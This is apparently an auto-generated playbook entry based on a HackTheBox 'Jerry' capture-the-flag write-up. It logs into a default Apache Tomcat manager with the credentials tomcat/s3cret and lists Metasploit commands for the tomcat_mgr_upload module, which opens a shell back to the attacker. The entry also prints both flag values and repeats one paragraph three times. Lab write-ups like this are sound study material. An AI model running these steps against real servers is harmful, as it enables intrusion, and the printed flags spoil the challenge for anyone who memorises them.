# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34969A1C3FB893D1`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Jerry/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Jerry/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTFs
**Difficulty:** 

## Description

When we go to http://{target_ip}:8080/, we see that the machine is running a default apache tomcat server, which is vulnerable. The site has a manager app that asks for some login info. Because its a default server, I decided to try out default credentials this had a couple to try out eventually, I got a username of tomcat and password of s3cret to work If you wanted to, you could probably use hydra and some wordlists to get this, but I didn't think it was too necessary We can use metasploit for this note: {target_ip} should be replaced with your local ip (i used the one for my vpn tun0 interface) when i cd into C:\Users\Administrator\Desktop\flags, i can type cat "2 for the price of 1.txt"

## Concept

When we go to http://{target_ip}:8080/, we see that the machine is running a default apache tomcat server, which is vulnerable. The site has a manager app that asks for some login info. Because its a default server, I decided to try out default credentials this had a couple to try out eventually, I got a username of tomcat and password of s3cret to work If you wanted to, you could probably use hydra and some wordlists to get this, but I didn't think it was too necessary We can use metasploit for this note: {target_ip} should be replaced with your local ip (i used the one for my vpn tun0 interface) when i cd into C:\Users\Administrator\Desktop\flags, i can type cat "2 for the price of 1.txt"

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- tomcat

## Tools

nmap, file, hydra

## Phases

### analysis: tomcat

When we go to http://{target_ip}:8080/, we see that the machine is running a default apache tomcat server, which is vulnerable. The site has a manager app that asks for some login info. Because its a default server, I decided to try out default credentials this had a couple to try out eventually, I got a username of tomcat and password of s3cret to work If you wanted to, you could probably use hydra and some wordlists to get this, but I didn't think it was too necessary We can use metasploit for

Documented artifact:
search tomcat
use exploit/multi/http/tomcat_mgr_upload
show options
set HttpUsername tomcat
set HttpPassword s3cret
set RHOST {target_ip}
set RPORT 8080
set LHOST {target_ip}
run

**Expected:** user.txt
7004dbcef0f854e0fb401875f26ebd00

root.txt
04a8b36e1545a455393d067e772fe90e

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Jerry/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Jerry/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
